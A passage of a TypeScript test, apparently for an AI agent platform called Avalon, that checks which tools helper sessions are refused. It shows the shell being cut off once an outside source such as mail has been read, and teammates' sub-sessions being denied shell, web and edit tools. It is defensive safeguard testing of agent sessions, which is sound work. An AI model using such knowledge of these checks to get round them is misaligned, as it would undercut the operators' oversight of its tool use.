      // The turn started research helpers: its task reads on Avalon's endpoint, and nothing else runs.
      yield* sql`INSERT INTO avalon_helper_batches (org_id, wakeup_id, agent_id, started_at,
          deadline_at)
        VALUES (${orgId}, 'wake-owner', ${agentId}, 0, 1)`;
      assert.isUndefined(yield* denial(child, "mcp__t3-code__space_find", { kind: "x" }));
      assert.isUndefined(yield* denial(child, "ToolSearch", { query: "mail" }));
      for (const [tool, toolInput] of [
        ["Bash", shell],
        ["Read", { file_path: "notes.md" }],
        ["WebSearch", { query: "invented vendor" }],
        ["WebFetch", { url: "https://example.com/docs" }],
      ] as const)
        expect.soft(yield* denial(child, tool, toolInput), tool).toBe(HELPER_SESSION_REFUSAL);
      // A helper for the owner, who typed the ask, has her shell; after an outside read the shell
      // stops, and Avalon's tools still answer to the endpoint.
      const ownerId = `${orgId}:owner`;
      yield* sql`UPDATE avalon_wakeups SET aborted_at = NULL WHERE wakeup_id = 'wake-owner'`;
      yield* sql`UPDATE avalon_people SET access = 'owner' WHERE person_id = ${ownerId}`;
      yield* sql`UPDATE avalon_helper_batches SET for_person_id = ${ownerId}
        WHERE wakeup_id = 'wake-owner'`;
      yield* sql`INSERT OR IGNORE INTO avalon_chat_members (member_id, org_id, chat_id, principal_kind,
          person_id, role, joined_at)
        VALUES ('m-helper-owner', ${orgId}, ${`${orgId}:owner-chat`}, 'person', ${ownerId}, 'owner',
          '2026-11-08T00:00:00.000Z')`;
      yield* sql`INSERT INTO avalon_messages (message_id, org_id, chat_id, seq, author_kind,
          author_person_id, author_member_id, author_role, kind, body, mentions_json, status, created_at)
        VALUES ('msg-helper-ask', ${orgId}, ${`${orgId}:owner-chat`}, 98, 'human', ${ownerId},
          'm-helper-owner', 'owner', 'text', 'Check the depot mail.', '[]', 'posted',
          '2026-11-08T00:00:00.000Z')`;
      yield* sql`INSERT INTO avalon_events (event_id, org_id, agent_id, tag, priority, json,
          received_at, queued_at, state, wakeup_id)
        VALUES ('wake-owner:ask', ${orgId}, ${agentId}, 'chat.message', 'P1',
          ${JSON.stringify({
            _tag: "chat.message",
            chatId: `${orgId}:owner-chat`,
            messageId: "msg-helper-ask",
          })}, 0, 0, 'done', 'wake-owner')`;
      const asker = yield* open("child-owner");
      assert.isUndefined(yield* denial(asker, "Bash", shell));
      yield* sql`INSERT INTO avalon_wakeup_outside_reads (org_id, wakeup_id, read_at, source)
        VALUES (${orgId}, 'wake-owner', 0, 'conn_mail')`;
      assert.strictEqual(yield* denial(asker, "Bash", shell), SESSION_REFUSAL.outside);
      assert.isUndefined(yield* denial(asker, "mcp__t3-code__space_find", { kind: "x" }));
      yield* sql`DELETE FROM avalon_wakeup_outside_reads WHERE wakeup_id = 'wake-owner'`;
      yield* sql`DELETE FROM avalon_events WHERE event_id = 'wake-owner:ask'`;
      yield* sql`UPDATE avalon_helper_batches SET for_person_id = NULL WHERE wakeup_id = 'wake-owner'`;
      yield* sql`UPDATE avalon_wakeups SET aborted_at = 1 WHERE wakeup_id = 'wake-owner'`;

      // A teammate's turn: no child or grandchild ever gets a shell or T3's tools.
      for (const threadId of ["child-mate", "grandchild-mate"]) {
        const session = yield* open(threadId);
        assert.strictEqual(yield* denial(session, "Bash", shell), SESSION_REFUSAL.shared);
        assert.strictEqual(
          yield* denial(session, "WebSearch", { query: "invented vendor" }),
          SESSION_REFUSAL.shared,
        );
        assert.strictEqual(
          yield* denial(session, "WebFetch", { url: "https://example.com/docs" }),
          SESSION_REFUSAL.shared,
        );
        assert.strictEqual(
          yield* denial(session, "Edit", { file_path: "x" }),
          SESSION_REFUSAL.shared,
        );
        assert.strictEqual(
          yield* denial(session, "mcp__t3-code__t3_thread_launch", {}),
          SESSION_REFUSAL.shared,
        );
      }
    }).pipe(
      Effect.scoped,
      Effect.provide(
        Layer.mergeAll(
          ServerConfig.layerTest(process.cwd(), { prefix: "avalon-lead-delegated-" }),
          AvalonPersistence.layer.pipe(Layer.provideMerge(makeMigratedSqliteLayer())),
        ).pipe(Layer.provideMerge(NodeServices.layer)),
      ),
    ),
);
